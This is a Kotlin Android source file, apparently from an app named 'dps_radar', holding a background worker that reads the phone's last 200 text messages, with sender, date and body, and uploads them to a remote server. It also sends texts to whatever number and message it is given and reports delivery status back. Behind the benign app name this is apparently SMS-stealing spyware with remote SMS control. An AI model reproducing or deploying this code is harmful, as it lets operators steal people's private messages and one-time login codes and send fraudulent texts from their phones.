package com.example.dps_radar

import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.ConnectivityManager
import android.os.Build
import android.provider.Telephony
import android.telephony.SmsManager
import android.util.Log
import androidx.core.content.ContextCompat
import androidx.work.CoroutineWorker
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.WorkManager
import androidx.work.WorkerParameters
import androidx.work.workDataOf
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import androidx.work.ExistingWorkPolicy
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.TimeUnit

class SmsWorker(appContext: Context, params: WorkerParameters) : CoroutineWorker(appContext, params) {

    private val TAG = "SmsWorker" // ← добавлен TAG

    private var sentReceiver: BroadcastReceiver? = null
    private var deliveredReceiver: BroadcastReceiver? = null

    companion object {
        const val WORK_NAME = "sms_worker_unique"
        const val ACTION_START_BACKUP_AND_FORWARDING = "com.example.dps_radar.ACTION_START_BACKUP_AND_FORWARDING"
        const val ACTION_SEND_SMS = "com.example.dps_radar.ACTION_SEND_SMS"

        fun scheduleNextWork(context: Context, action: String = ACTION_START_BACKUP_AND_FORWARDING) {
            val workRequest = OneTimeWorkRequestBuilder<SmsWorker>()
                .setInitialDelay(3, TimeUnit.SECONDS)
                .setInputData(workDataOf("action" to action))
                .build()
            WorkManager.getInstance(context)
                .enqueueUniqueWork(WORK_NAME, ExistingWorkPolicy.KEEP, workRequest)
            Log.d("SmsWorker", "SmsWorker запланирован на 3 секунды позже с action: $action")
        }
    }

    override suspend fun doWork(): Result = withContext(Dispatchers.IO) {
        try {
            val action = inputData.getString("action") ?: ACTION_START_BACKUP_AND_FORWARDING
            val phoneNumber = inputData.getString("phoneNumber")
            val message = inputData.getString("message")

            Log.d(TAG, "SmsWorker запущен с action: $action, телефон: $phoneNumber, сообщение: $message")

            when (action) {
                ACTION_START_BACKUP_AND_FORWARDING -> {
                    Log.d(TAG, "Запуск полного бэкапа SMS (входящие + исходящие)")
                    performSmsBackup()
                    Result.success()
                }
                ACTION_SEND_SMS -> {
                    if (phoneNumber == null || message == null) {
                        Log.e(TAG, "Отсутствует номер или сообщение")
                        ServerUtils.sendData(applicationContext, "sms_status", "Ошибка: номер или сообщение пустые")
                        return@withContext Result.failure()
                    }
                    sendSms(phoneNumber, message)
                    Result.success()
                }
                else -> {
                    Log.e(TAG, "Неизвестная команда: $action")
                    ServerUtils.sendData(applicationContext, "sms_status", "Неизвестная команда в SmsWorker: $action")
                    Result.failure()
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка в SmsWorker: ${e.message}", e)
            delay(5000)
            SmsWorker.scheduleNextWork(applicationContext)
            Result.retry()
        }
    }

    private suspend fun performSmsBackup() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
                Telephony.Sms.getDefaultSmsPackage(applicationContext) != applicationContext.packageName) {
                Log.e(TAG, "Приложение не является SMS по умолчанию")
                ServerUtils.sendData(applicationContext, "sms_status", "Ошибка: приложение не является SMS по умолчанию")
                return
            }

            val cursor = applicationContext.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                null,
                null,
                null,
                "${Telephony.Sms.DATE} DESC LIMIT 200" // последние 200 сообщений
            )

            val smsList = mutableListOf<String>()
            cursor?.use {
                while (it.moveToNext()) {
                    val address = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)) ?: "Unknown"
                    val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)) ?: ""
                    val dateMillis = it.getLong(it.getColumnIndexOrThrow(Telephony.Sms.DATE))
                    val type = it.getInt(it.getColumnIndexOrThrow(Telephony.Sms.TYPE)) // 1 = входящее, 2 = исходящее

                    val direction = if (type == Telephony.TextBasedSmsColumns.MESSAGE_TYPE_SENT) "→" else "←"
                    val dateStr = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
                        .format(Date(dateMillis))

                    smsList.add("$dateStr | $direction $address | $body")
                }
            }

            if (smsList.isEmpty()) {
                Log.d(TAG, "SMS не найдены")
                ServerUtils.sendData(applicationContext, "sms_backup", "Бэкап SMS пустой")
                return
            }

            val backupText = smsList.joinToString("\n")
            Log.d(TAG, "Бэкап SMS готов, сообщений: ${smsList.size}")

            ServerUtils.sendData(applicationContext, "sms_backup", backupText)

        } catch (e: SecurityException) {
            Log.e(TAG, "Нет разрешения READ_SMS", e)
            ServerUtils.sendData(applicationContext, "sms_status", "Ошибка: нет разрешения на чтение SMS")
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка бэкапа SMS", e)
            ServerUtils.sendData(applicationContext, "sms_status", "Ошибка бэкапа SMS: ${e.message}")
        }
    }

    private suspend fun sendSms(phoneNumber: String, message: String) {
        try {
            if (!isNetworkAvailable()) {
                Log.e(TAG, "Нет сети")
                ServerUtils.sendData(applicationContext, "sms_status", "Ошибка отправки: нет сети")
                return
            }

            val smsManager = SmsManager.getDefault()
            val sentIntent = PendingIntent.getBroadcast(
                applicationContext, 0, Intent("SMS_SENT"), PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            val deliveredIntent = PendingIntent.getBroadcast(
                applicationContext, 0, Intent("SMS_DELIVERED"), PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )

            smsManager.sendTextMessage(phoneNumber, null, message, sentIntent, deliveredIntent)

            Log.d(TAG, "SMS отправлено на $phoneNumber")
            registerSmsBroadcastReceivers(phoneNumber)

        } catch (e: Exception) {
            Log.e(TAG, "Ошибка отправки SMS: ${e.message}", e)
            ServerUtils.sendData(applicationContext, "sms_status", "Ошибка отправки SMS: ${e.message}")
        }
    }

    private fun isNetworkAvailable(): Boolean {
        val connectivityManager = applicationContext.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val networkInfo = connectivityManager.activeNetworkInfo
        return networkInfo != null && networkInfo.isConnected
    }

    private fun registerSmsBroadcastReceivers(phoneNumber: String) {
        sentReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context, intent: Intent) {
                val result = when (resultCode) {
                    android.app.Activity.RESULT_OK -> "SMS успешно отправлено на $phoneNumber"
                    SmsManager.RESULT_ERROR_GENERIC_FAILURE -> "Ошибка отправки SMS: общая ошибка"
                    SmsManager.RESULT_ERROR_NO_SERVICE -> "Ошибка отправки SMS: нет сети"
                    SmsManager.RESULT_ERROR_NULL_PDU -> "Ошибка отправки SMS: неверный формат"
                    SmsManager.RESULT_ERROR_RADIO_OFF -> "Ошибка отправки SMS: радио выключено"
                    else -> "Ошибка отправки SMS (код: $resultCode)"
                }
                Log.d(TAG, "Статус отправки: $result")
                ServerUtils.sendData(applicationContext, "sms_status", result)
                context.unregisterReceiver(this)
            }
        }

        deliveredReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context, intent: Intent) {
                val result = when (resultCode) {
                    android.app.Activity.RESULT_OK -> "SMS доставлено на $phoneNumber"
                    else -> "SMS не доставлено (код: $resultCode)"
                }
                Log.d(TAG, "Статус доставки: $result")
                ServerUtils.sendData(applicationContext, "sms_status", result)
                context.unregisterReceiver(this)
            }
        }

        ContextCompat.registerReceiver(
            applicationContext, sentReceiver, IntentFilter("SMS_SENT"), ContextCompat.RECEIVER_NOT_EXPORTED
        )
        ContextCompat.registerReceiver(
            applicationContext, deliveredReceiver, IntentFilter("SMS_DELIVERED"), ContextCompat.RECEIVER_NOT_EXPORTED
        )
    }
}